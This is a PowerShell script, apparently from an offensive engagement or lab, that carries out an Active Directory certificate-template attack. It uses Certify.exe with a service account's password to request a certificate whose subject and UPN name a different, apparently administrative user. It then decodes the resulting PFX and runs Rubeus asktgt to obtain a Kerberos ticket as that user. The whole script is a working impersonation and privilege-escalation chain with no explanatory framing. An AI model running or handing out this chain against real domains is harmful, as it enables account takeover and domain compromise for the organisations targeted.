$ErrorActionPreference='Continue'
Remove-Item C:\Temp\reqout.txt -ErrorAction SilentlyContinue
& C:\Temp\Certify.exe request --ca ca01.corp.mizanchain.com\MizanChain-Root-CA --template MizanVPNUser --subject "CN=adm.r.cruz" --upn adm.r.cruz@corp.mizanchain.com --username corp.mizanchain.com\svc_settle --password "<svc_settle password>" --out-file C:\Temp\reqout.txt 2>&1 | Out-Null
Start-Sleep 2
"=== REQTAIL"
(Get-Content C:\Temp\reqout.txt -Raw).Substring([Math]::Max(0,(Get-Content C:\Temp\reqout.txt -Raw).Length-400))
$lines = Get-Content C:\Temp\reqout.txt
$b64 = ($lines | Where-Object { $_ -match '^[A-Za-z0-9+/=]{200,}$' }) -join ''
"B64LEN $($b64.Length)"
if($b64.Length -gt 500){ [IO.File]::WriteAllBytes('C:\Temp\ad3.pfx',[Convert]::FromBase64String($b64)); "PFX " + (Get-Item C:\Temp\ad3.pfx).Length }
"=== TGT"
$t = & C:\Temp\Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad3.pfx /domain:corp.mizanchain.com /dc:10.10.1.10 /outfile:C:\Temp\ad3.kirbi /nowrap 2>&1 | Out-String
$t.Substring([Math]::Max(0,$t.Length-1200))
"=== KIRBI"; if(Test-Path C:\Temp\ad3.kirbi){ (Get-Item C:\Temp\ad3.kirbi).Length }